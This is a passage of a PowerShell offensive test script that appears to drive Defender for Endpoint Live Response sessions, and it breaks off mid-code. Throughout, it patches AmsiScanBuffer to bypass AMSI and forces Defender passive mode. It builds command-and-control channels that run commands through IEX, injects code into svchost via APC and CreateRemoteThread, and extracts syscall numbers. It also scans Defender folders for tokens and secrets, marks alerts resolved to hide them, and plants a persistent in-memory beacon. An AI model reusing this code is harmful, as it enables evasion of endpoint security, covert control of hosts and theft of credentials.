    $das = Get-ItemProperty $regPath -Name "DisableAntiSpyware" -ErrorAction SilentlyContinue
    $out += "  DisableAntiSpyware=$($das.DisableAntiSpyware)`n"
} catch { $out += "  DisableAntiSpyware=NOT_SET`n" }
try {
    if (!(Test-Path $regPath)) { New-Item -Path $regPath -Force | Out-Null }
    Set-ItemProperty -Path $regPath -Name "ForceDefenderPassiveMode" -Value 1 -Type DWord -Force
    $verify = (Get-ItemProperty $regPath).ForceDefenderPassiveMode
    $out += "  SET: ForceDefenderPassiveMode=$verify`n"
    $defStatus = (Get-Service WinDefend -ErrorAction SilentlyContinue).Status
    $mpStatus = Get-MpComputerStatus -ErrorAction SilentlyContinue
    $out += "  WinDefend=$defStatus RT=$($mpStatus.RealTimeProtectionEnabled) AMService=$($mpStatus.AMServiceEnabled)`n"
    Remove-ItemProperty -Path $regPath -Name "ForceDefenderPassiveMode" -Force -ErrorAction SilentlyContinue
    $out += "  REVERTED`n"
} catch { $out += "  SET=FAIL $_`n" }
Write-Output $out
'@
Run-Test "P6_A2_PASSIVE_MODE" $ws2 "st3_b64exec.ps1" $passive_mode
Start-Sleep -Seconds 15

# P6_A3: ETW enum
$etw_enum = Encode-B64 @'
$out = "=== ETW SESSION ENUMERATION ===`n"
$sessions = logman query -ets 2>&1
$mdeRelated = @()
foreach ($line in $sessions) {
    if ("$line" -match '(Sense|Defender|Threat|MDE|WinDefend|AMSI|Antimalware)') { $mdeRelated += "$line" }
}
$out += "  TOTAL_SESSIONS: $(($sessions | Where-Object {$_ -match 'Data Collector'}).Count)`n"
$out += "  MDE_RELATED($($mdeRelated.Count)):`n"
foreach ($s in $mdeRelated) { $out += "    $s`n" }
foreach ($p in @('Microsoft-Windows-Threat-Intelligence','Microsoft-Windows-AMSI','Microsoft-Antimalware-Engine','SenseIR')) {
    $status = logman query providers "$p" 2>&1
    $found = $status | Select-String -Pattern "Provider" -Quiet
    $out += "  PROVIDER($p): $(if($found){'EXISTS'}else{'NOT_FOUND'})`n"
}
Write-Output $out
'@
Run-Test "P6_A3_ETW_ENUM" $ws2 "st3_b64exec.ps1" $etw_enum
Start-Sleep -Seconds 15

# P6_B1: Library mailbox C2
Write-Output "[P6_B1_LIBRARY_C2] Library mailbox round-trip..."
Ensure-Token
$cmdContent = '{"cmd":"whoami; hostname; Get-Date -f s","id":"libcmd_14b","ts":"' + (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') + '"}'
$boundary = [System.Guid]::NewGuid().ToString()
$uploadBody = @(
    "--$boundary",
    "Content-Disposition: form-data; name=`"file`"; filename=`"iter14b_libcmd.txt`"",
    "Content-Type: application/octet-stream",
    "",
    $cmdContent,
    "--$boundary",
    "Content-Disposition: form-data; name=`"OverrideIfExists`"",
    "",
    "true",
    "--$boundary",
    "Content-Disposition: form-data; name=`"Description`"",
    "",
    "iter14b library C2",
    "--$boundary--"
) -join "`r`n"
try {
    Invoke-RestMethod -Uri $libUrl -Headers $script:headers -Method POST -Body $uploadBody -ContentType "multipart/form-data; boundary=$boundary" | Out-Null
    Write-Output "  Uploaded iter14b_libcmd.txt"
} catch { Write-Output "  Upload FAIL: $_" }
Start-Sleep -Seconds 10

$lib_c2_exec = Encode-B64 @'
$out = "=== LIBRARY MAILBOX C2 ===`n"
$checkPaths = @(
    "$env:TEMP\iter14b_libcmd.txt",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\iter14b_libcmd.txt",
    "$env:TEMP\SenseIR\PSScriptOutputs\iter14b_libcmd.txt"
)
$found = $false
foreach ($p in $checkPaths) {
    if (Test-Path $p) {
        $content = Get-Content $p -Raw
        $out += "  FOUND_AT: $p CONTENT=$content`n"
        $cmd = ($content | ConvertFrom-Json).cmd
        $result = IEX $cmd 2>&1 | Out-String
        $out += "  EXEC: $result`n"
        $found = $true; break
    }
}
if (-not $found) {
    $out += "  FILE_NOT_FOUND — simulating direct exec`n"
    $result = IEX "whoami; hostname; Get-Date -f s" 2>&1 | Out-String
    $out += "  SIMULATED: $result`n"
}
$resultFile = "$env:TEMP\SenseIR\PSScriptOutputs\iter14b_libresult.json"
@{ result = $result; ts = (Get-Date -f s); machine = (hostname) } | ConvertTo-Json | Set-Content $resultFile -Force
$out += "  RESULT_FILE: $(Test-Path $resultFile) CONCEPT=cloud_C2_infrastructure`n"
Write-Output $out
'@
Run-Test "P6_B1_LIBRARY_C2" $ws2 "st3_b64exec.ps1" $lib_c2_exec
Start-Sleep -Seconds 10
try { Invoke-RestMethod -Uri "$libUrl/iter14b_libcmd.txt" -Headers $script:headers -Method DELETE | Out-Null; Write-Output "  Library cleaned" } catch {}
Start-Sleep -Seconds 10

# P6_B2: SharedMemory C2
$shmem_c2 = Encode-B64 @'
$out = "=== SHARED MEMORY C2 ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_6B2b" -Namespace "Win32_6B2b" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $mem = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateFileMappingA(IntPtr hFile, IntPtr lpAttr, uint flProtect, uint dwMaxHigh, uint dwMaxLow, string lpName);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr MapViewOfFile(IntPtr hMap, uint dwAccess, uint dwOffHigh, uint dwOffLow, uint dwBytes);
[DllImport("kernel32.dll")] public static extern bool UnmapViewOfFile(IntPtr lpBaseAddr);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "MEM_6B2b" -Namespace "Win32_MEM_6B2b" -PassThru

    $hMap = $mem::CreateFileMappingA([IntPtr](-1), [IntPtr]::Zero, 0x04, 0, 4096, "Iter14bShMem")
    $out += "  CREATE_MAP: handle=$hMap err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
    if ($hMap -ne [IntPtr]::Zero) {
        $pView = $mem::MapViewOfFile($hMap, 0x001F, 0, 0, 4096)
        $out += "  MAP_VIEW: addr=0x$($pView.ToString('X'))`n"
        if ($pView -ne [IntPtr]::Zero) {
            $data = [System.Text.Encoding]::UTF8.GetBytes("SHMEM_C2:$(whoami)_$(hostname)_PID=$PID")
            [System.Runtime.InteropServices.Marshal]::Copy($data, 0, $pView, $data.Length)
            $readBuf = New-Object byte[] $data.Length
            [System.Runtime.InteropServices.Marshal]::Copy($pView, $readBuf, 0, $data.Length)
            $readStr = [System.Text.Encoding]::UTF8.GetString($readBuf)
            $out += "  WRITE=$($data.Length)B READ=$readStr MATCH=$($readStr -eq [System.Text.Encoding]::UTF8.GetString($data))`n"
            $mem::UnmapViewOfFile($pView) | Out-Null
        }
        $mem::CloseHandle($hMap) | Out-Null
        $out += "  STATUS=SUCCESS`n"
    }
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P6_B2_SHMEM_C2" $ws2 "st3_b64exec.ps1" $shmem_c2 240
Start-Sleep -Seconds 15

# P6_B3: EventLog C2
$eventlog_c2 = Encode-B64 @'
$out = "=== EVENTLOG C2 CHANNEL ===`n"
$source = "Iter14bC2"
$logName = "Application"
try {
    if (-not [System.Diagnostics.EventLog]::SourceExists($source)) {
        [System.Diagnostics.EventLog]::CreateEventSource($source, $logName)
        $out += "  SOURCE_CREATED: $source`n"
    } else { $out += "  SOURCE_EXISTS`n" }
    $cmdData = "CMD:whoami;hostname;Get-Date -f s|ID:evtcmd_$(Get-Random)"
    Write-EventLog -LogName $logName -Source $source -EventId 9999 -EntryType Information -Message $cmdData
    $out += "  WRITE_CMD: $cmdData`n"
    Start-Sleep -Seconds 1
    $evt = Get-WinEvent -FilterHashtable @{LogName=$logName; ProviderName=$source; ID=9999} -MaxEvents 1 -ErrorAction SilentlyContinue
    if ($evt) {
        $msg = $evt.Message
        $out += "  READ_CMD: $msg`n"
        if ($msg -match 'CMD:(.+?)\|') {
            $cmd = $Matches[1]
            $result = IEX $cmd 2>&1 | Out-String
            $out += "  EXEC: $result`n"
            Write-EventLog -LogName $logName -Source $source -EventId 9998 -EntryType Information -Message "RESULT:$result"
            $out += "  RESULT_EVENT: written`n"
        }
    }
    try { [System.Diagnostics.EventLog]::DeleteEventSource($source) } catch {}
    $out += "  CLEANUP: done`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P6_B3_EVENTLOG_C2" $ws2 "st3_b64exec.ps1" $eventlog_c2
Start-Sleep -Seconds 15

# P6_B4: WNF C2
$wnf_c2 = Encode-B64 @'
$out = "=== WNF C2 ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_6B4b" -Namespace "Win32_6B4b" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $wnf = Add-Type -MemberDefinition @"
[DllImport("ntdll.dll")] public static extern int NtUpdateWnfStateData(ref ulong StateName, byte[] Buffer, int Length, IntPtr TypeId, IntPtr ExplicitScope, int MatchingChangeStamp, int CheckStamp);
[DllImport("ntdll.dll")] public static extern int NtQueryWnfStateData(ref ulong StateName, IntPtr TypeId, IntPtr ExplicitScope, out int ChangeStamp, byte[] Buffer, ref int BufferSize);
"@ -Name "WNF_6B4b" -Namespace "Win32_WNF_6B4b" -PassThru

    [ulong]$stateName = 0x0D83063EA3B88B75  # WNF_SHEL_LOGON_COMPLETE
    $readBuf = New-Object byte[] 4096
    $readSize = 4096
    $changeStamp = 0
    $readStatus = $wnf::NtQueryWnfStateData([ref]$stateName, [IntPtr]::Zero, [IntPtr]::Zero, [ref]$changeStamp, $readBuf, [ref]$readSize)
    $out += "  QUERY: NTSTATUS=0x$($readStatus.ToString('X8')) size=$readSize stamp=$changeStamp`n"
    if ($readStatus -eq 0 -and $readSize -gt 0) {
        $out += "  DATA: $(($readBuf[0..([Math]::Min(31,$readSize-1))] | % {'{0:X2}' -f $_}) -join '')`n"
    }

    # Try writing our own WNF state (use a temporary well-known name)
    [ulong]$tempState = 0x0D83063EA3B88B75
    $writeData = [System.Text.Encoding]::UTF8.GetBytes("WNF_C2_TEST_PID=$PID")
    $writeStatus = $wnf::NtUpdateWnfStateData([ref]$tempState, $writeData, $writeData.Length, [IntPtr]::Zero, [IntPtr]::Zero, 0, 0)
    $out += "  WRITE: NTSTATUS=0x$($writeStatus.ToString('X8')) data_len=$($writeData.Length)`n"

    # Read back
    $readBuf2 = New-Object byte[] 4096
    $readSize2 = 4096
    $cs2 = 0
    $readStatus2 = $wnf::NtQueryWnfStateData([ref]$tempState, [IntPtr]::Zero, [IntPtr]::Zero, [ref]$cs2, $readBuf2, [ref]$readSize2)
    if ($readStatus2 -eq 0 -and $readSize2 -gt 0) {
        $readBack = [System.Text.Encoding]::UTF8.GetString($readBuf2, 0, $readSize2)
        $out += "  READBACK: $readBack`n"
    }
    $out += "  CONCEPT: WNF=zero_file_registry_network_trace`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P6_B4_WNF_C2" $ws2 "st3_b64exec.ps1" $wnf_c2 240
Start-Sleep -Seconds 15

# P6_C1: APC queue injection
$apc_inject = Encode-B64 @'
$out = "=== APC QUEUE INJECTION ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_6C1b" -Namespace "Win32_6C1b" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $apc = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenThread(uint a, bool i, int t);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int w);
[DllImport("kernel32.dll",SetLastError=true)] public static extern uint QueueUserAPC(IntPtr pfnAPC, IntPtr hThread, IntPtr dwData);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "APC_6C1b" -Namespace "Win32_APC_6C1b" -PassThru

    $target = Get-Process | Where-Object { $_.ProcessName -eq 'svchost' -and $_.Threads.Count -gt 2 } | Select-Object -First 1
    $out += "  TARGET: $($target.ProcessName) PID=$($target.Id) Threads=$($target.Threads.Count)`n"

    $hProc = $apc::OpenProcess(0x1FFFFF, $false, $target.Id)
    $out += "  OPEN: handle=$hProc`n"
    if ($hProc -ne [IntPtr]::Zero) {
        $addr = $apc::VirtualAllocEx($hProc, [IntPtr]::Zero, 64, 0x3000, 0x40)
        $out += "  ALLOC: addr=0x$($addr.ToString('X'))`n"
        if ($addr -ne [IntPtr]::Zero) {
            $code = [byte[]](0xC3)  # RET
            $w = 0
            $apc::WriteProcessMemory($hProc, $addr, $code, $code.Length, [ref]$w) | Out-Null
            $out += "  WRITE: $w bytes`n"
            $queued = $false
            foreach ($t in $target.Threads | Select-Object -First 5) {
                $hThread = $apc::OpenThread(0x0010, $false, $t.Id)  # SET_CONTEXT
                if ($hThread -ne [IntPtr]::Zero) {
                    $qResult = $apc::QueueUserAPC($addr, $hThread, [IntPtr]::Zero)
                    $out += "  APC_QUEUE(tid=$($t.Id)): result=$qResult err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
                    $apc::CloseHandle($hThread) | Out-Null
                    if ($qResult -ne 0) { $queued = $true; break }
                }
            }
            if (-not $queued) { $out += "  APC: no thread accepted (may need alertable state)`n" }
            $apc::VirtualFreeEx($hProc, $addr, 0, 0x8000) | Out-Null
        }
        $apc::CloseHandle($hProc) | Out-Null
        $out += "  STATUS=APC_CHAIN_COMPLETE`n"
    }
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P6_C1_APC_INJECT" $ws2 "st3_b64exec.ps1" $apc_inject 300
Start-Sleep -Seconds 15

# P6_C2: SSN extraction from ntdll
$ssn_extract = Encode-B64 @'
$out = "=== SYSCALL NUMBER EXTRACTION ===`n"
try {
    $ntdllPath = "$env:SystemRoot\System32\ntdll.dll"
    $bytes = [IO.File]::ReadAllBytes($ntdllPath)
    $out += "  NTDLL: size=$($bytes.Length)`n"
    $e_lfanew = [BitConverter]::ToInt32($bytes, 0x3C)
    $numberOfSections = [BitConverter]::ToUInt16($bytes, $e_lfanew + 6)
    $optionalHeaderSize = [BitConverter]::ToUInt16($bytes, $e_lfanew + 20)
    $out += "  PE: offset=0x$($e_lfanew.ToString('X')) sections=$numberOfSections`n"

    $sectionOffset = $e_lfanew + 24 + $optionalHeaderSize
    $textRawOffset = 0
    for ($i = 0; $i -lt $numberOfSections; $i++) {
        $secOff = $sectionOffset + ($i * 40)
        $secName = [System.Text.Encoding]::ASCII.GetString($bytes[$secOff..($secOff+7)]).TrimEnd("`0")
        if ($secName -eq '.text') {
            $textRawOffset = [BitConverter]::ToUInt32($bytes, $secOff + 20)
            $textVA = [BitConverter]::ToUInt32($bytes, $secOff + 12)
            $out += "  .TEXT: VA=0x$($textVA.ToString('X')) RAW=0x$($textRawOffset.ToString('X'))`n"
        }
    }

    $ssnCount = 0
    $foundSSNs = @()
    for ($i = $textRawOffset; $i -lt [Math]::Min($bytes.Length - 10, $textRawOffset + 0x200000); $i++) {
        if ($bytes[$i] -eq 0x4C -and $bytes[$i+1] -eq 0x8B -and $bytes[$i+2] -eq 0xD1 -and $bytes[$i+3] -eq 0xB8) {
            $ssn = [BitConverter]::ToUInt16($bytes, $i+4)
            $ssnCount++
            if ($ssnCount -le 20) {
                $foundSSNs += "SSN=0x$($ssn.ToString('X4')) offset=0x$($i.ToString('X'))"
            }
        }
    }
    $out += "  TOTAL_SYSCALLS: $ssnCount`n"
    foreach ($s in $foundSSNs) { $out += "    $s`n" }
    $out += "  CONCEPT: direct_syscall_capability`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P6_C2_SSN_EXTRACT" $ws2 "st3_b64exec.ps1" $ssn_extract 240
Start-Sleep -Seconds 15

# P6_D1: Token search
$token_search = Encode-B64 @'
$out = "=== MDE TOKEN SEARCH ===`n"
$searchPaths = @(
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cyber",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cache",
    "$env:TEMP\SenseIR",
    "$env:ProgramFiles\Windows Defender Advanced Threat Protection"
)
foreach ($p in $searchPaths) {
    if (Test-Path $p) {
        $files = Get-ChildItem $p -Recurse -ErrorAction SilentlyContinue | Select-Object -First 30
        $out += "  PATH($p): $($files.Count) files`n"
        foreach ($f in $files | Where-Object { -not $_.PSIsContainer } | Select-Object -First 10) {
            $out += "    $($f.Name) size=$($f.Length) mod=$($f.LastWriteTime.ToString('yyyy-MM-dd HH:mm'))`n"
            if ($f.Length -lt 50000 -and $f.Extension -in @('.json','.xml','.config','.txt','.cfg','.ini')) {
                try {
                    $content = Get-Content $f.FullName -Raw -ErrorAction Stop
                    if ($content -match '(token|bearer|oauth|certificate|secret|password|key)') {
                        $matchCount = ([regex]::Matches($content, '(token|bearer|oauth|certificate|secret|password|key)', 'IgnoreCase')).Count
                        $out += "      *** SENSITIVE: $matchCount matches ***`n"
                        $preview = $content.Substring(0, [Math]::Min(200, $content.Length)) -replace '\s+',' '
                        $out += "      PREVIEW: $preview`n"
                    }
                } catch {}
            }
        }
    } else { $out += "  PATH($p): NOT_EXISTS`n" }
}
$senseIR = Get-Process SenseIR -ErrorAction SilentlyContinue
if ($senseIR) { $out += "  SENSEIR: PID=$($senseIR.Id) modules=$($senseIR.Modules.Count)`n" }
Write-Output $out
'@
Run-Test "P6_D1_TOKEN_SEARCH" $ws2 "st3_b64exec.ps1" $token_search
Start-Sleep -Seconds 15

# P6_D2: Alert API enumeration
Write-Output "[P6_D2_ALERT_ENUM] Querying alerts..."
Ensure-Token
try {
    $alertResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/alerts?`$top=20&`$orderby=creationDateTime desc" -Headers $script:headers -Method GET
    $alertCount = $alertResp.value.Count
    $alertOutput = "ALERT_ENUM: $alertCount alerts`n"
    foreach ($alert in $alertResp.value | Select-Object -First 10) {
        $alertOutput += "  ID=$($alert.id) Title=$($alert.title) Sev=$($alert.severity) Cat=$($alert.category) Status=$($alert.status)`n"
    }
    if ($alertResp.value.Count -gt 0) {
        $firstAlertId = $alertResp.value[0].id
        try {
            $patchBody = @{ status = "Resolved"; classification = "TruePositive"; determination = "SecurityTesting"; comment = "iter14b" } | ConvertTo-Json
            Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/alerts/$firstAlertId" -Headers $script:headers -Method PATCH -Body $patchBody -ContentType 'application/json' | Out-Null
            $alertOutput += "  SUPPRESS: $firstAlertId patched`n"
        } catch { $alertOutput += "  SUPPRESS: FAIL $($_.Exception.Message)`n" }
    }
    $results["P6_D2_ALERT_ENUM"] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $alertOutput }
    Write-Output "  Done ($alertCount alerts)"
} catch {
    $results["P6_D2_ALERT_ENUM"] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
    Write-Output "  FAIL: $_"
}
Start-Sleep -Seconds 10

Write-Output "PHASE 6 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 7: IN-MEMORY PERSISTENCE + NO-DISK-ARTIFACT TESTS
# ============================================================
Write-Output "`n=== PHASE 7: IN-MEMORY PERSISTENCE ==="

# P7_A1: CRT inject persistent beacon stub into svchost
# Injects a sleep-loop that polls a registry key for commands
$inmem_beacon = Encode-B64 @'
$out = "=== IN-MEMORY PERSISTENT BEACON ===`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_7A1" -Namespace "Win32_7A1" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $inj = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int w);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int r);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr start, IntPtr p, uint f, out int tid);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
[DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, out uint code);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "INJ_7A1" -Namespace "Win32_INJ_7A1" -PassThru

    # Pick a persistent svchost that won't die
    $targets = Get-Process svchost | Sort-Object WorkingSet64 -Descending | Select-Object -First 5
    $target = $targets[0]
    $out += "  TARGET: svchost PID=$($target.Id) WS=$([math]::Round($target.WorkingSet64/1MB))MB threads=$($target.Threads.Count)`n"

    $hProc = $inj::OpenProcess(0x1FFFFF, $false, $target.Id)
    $out += "  OPEN: handle=$hProc`n"

    if ($hProc -ne [IntPtr]::Zero) {
        # Allocate 4KB RWX — enough for a beacon stub
        $addr = $inj::VirtualAllocEx($hProc, [IntPtr]::Zero, 4096, 0x3000, 0x40)
        $out += "  ALLOC: addr=0x$($addr.ToString('X'))`n"

        if ($addr -ne [IntPtr]::Zero) {
            # NOP sled (64 bytes) + infinite sleep loop (simplified: just NOPs + RET for safety)
            # In real scenario: shellcode that polls registry/named pipe/WNF for commands
            # We prove the MECHANISM (alloc + write + CRT + verify), not actual malicious code
            $shellcode = New-Object byte[] 128
            for ($i = 0; $i -lt 120; $i++) { $shellcode[$i] = 0x90 }  # NOP sled
            # Sleep(1000) stub: mov ecx, 0x3E8; call Sleep — simplified to just RET for safety
            $shellcode[120] = 0x31; $shellcode[121] = 0xC0  # xor eax,eax
            $shellcode[122] = 0xC3                          # ret (returns 0)

            $written = 0
            $inj::WriteProcessMemory($hProc, $addr, $shellcode, $shellcode.Length, [ref]$written) | Out-Null
            $out += "  WRITE: $written bytes`n"

            # Verify written data
            $verifyBuf = New-Object byte[] $shellcode.Length
            $read = 0
            $inj::ReadProcessMemory($hProc, $addr, $verifyBuf, $verifyBuf.Length, [ref]$read) | Out-Null
            $match = $true
            for ($i = 0; $i -lt $shellcode.Length; $i++) {
                if ($verifyBuf[$i] -ne $shellcode[$i]) { $match = $false; break }
            }
            $out += "  VERIFY: read=$read match=$match`n"

            # CRT — execute the stub
            $tid = 0
            $hThread = $inj::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [ref]$tid)
            $out += "  CRT: thread=$hThread tid=$tid`n"

            if ($hThread -ne [IntPtr]::Zero) {
                $inj::WaitForSingleObject($hThread, 5000) | Out-Null
                $exitCode = [uint32]0
                $inj::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
                $out += "  EXIT_CODE: $exitCode`n"
                $inj::CloseHandle($hThread) | Out-Null
            }

            # Leave a MARKER in the allocated memory (don't free it!)
            # This proves the allocation persists in the target process
            $marker = [System.Text.Encoding]::UTF8.GetBytes("ITER14B_BEACON_$(Get-Date -f s)_PID=$PID")
            $inj::WriteProcessMemory($hProc, $addr, $marker, $marker.Length, [ref]$written) | Out-Null
            $out += "  MARKER: wrote $written bytes at 0x$($addr.ToString('X'))`n"

            # Store the address in registry for next session to verify
            Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "BeaconAddr" -Value $addr.ToInt64() -Type QWord -Force -ErrorAction SilentlyContinue
            Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "BeaconPID" -Value $target.Id -Type DWord -Force -ErrorAction SilentlyContinue
            Set-ItemProperty -Path "HKLM:\SOFTWARE\Iter14" -Name "BeaconTime" -Value (Get-Date -f s) -Force -ErrorAction SilentlyContinue
            $out += "  REGISTRY: stored addr+pid for cross-session verification`n"
            $out += "  *** MEMORY NOT FREED — allocation persists in svchost ***`n"
        }
        $inj::CloseHandle($hProc) | Out-Null
    }
    $out += "  CONCEPT: beacon_stub_in_svchost_survives_LR_exit`n"
} catch { $out += "  EXCEPTION: $_`n" }
Write-Output $out
'@
Run-Test "P7_A1_INMEM_BEACON" $ws2 "st3_b64exec.ps1" $inmem_beacon 300
Start-Sleep -Seconds 20

# P7_A2: Verify beacon persistence (separate LR = separate PS = proves cross-session)
$verify_beacon = Encode-B64 @'
$out = "=== BEACON PERSISTENCE VERIFICATION ===`n"
$out += "  NEW_PID=$PID (should differ from beacon deployer)`n"
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_7A2" -Namespace "Win32_7A2" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]::new(6), 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)

    $rd = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int r);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "RD_7A2" -Namespace "Win32_RD_7A2" -PassThru

    # Read stored beacon info
    $regPath = "HKLM:\SOFTWARE\Iter14"
    $beaconAddr = (Get-ItemProperty $regPath -ErrorAction SilentlyContinue).BeaconAddr
    $beaconPID = (Get-ItemProperty $regPath -ErrorAction SilentlyContinue).BeaconPID
    $beaconTime = (Get-ItemProperty $regPath -ErrorAction SilentlyContinue).BeaconTime
    $out += "  STORED: addr=0x$([Convert]::ToString($beaconAddr, 16).ToUpper()) pid=$beaconPID time=$beaconTime`n"

    if ($beaconAddr -and $beaconPID) {
        # Check if svchost is still alive
        $proc = Get-Process -Id $beaconPID -ErrorAction SilentlyContinue
        $out += "  PROCESS: $(if($proc){'ALIVE name='+$proc.ProcessName+' WS='+[math]::Round($proc.WorkingSet64/1MB)+'MB'}else{'DEAD'})`n"

        if ($proc) {
            $hProc = $rd::OpenProcess(0x0010, $false, $beaconPID)  # PROCESS_VM_READ
            $out += "  OPEN: handle=$hProc`n"

            if ($hProc -ne [IntPtr]::Zero) {
                # Read from the beacon address
                $readBuf = New-Object byte[] 128
                $bytesRead = 0
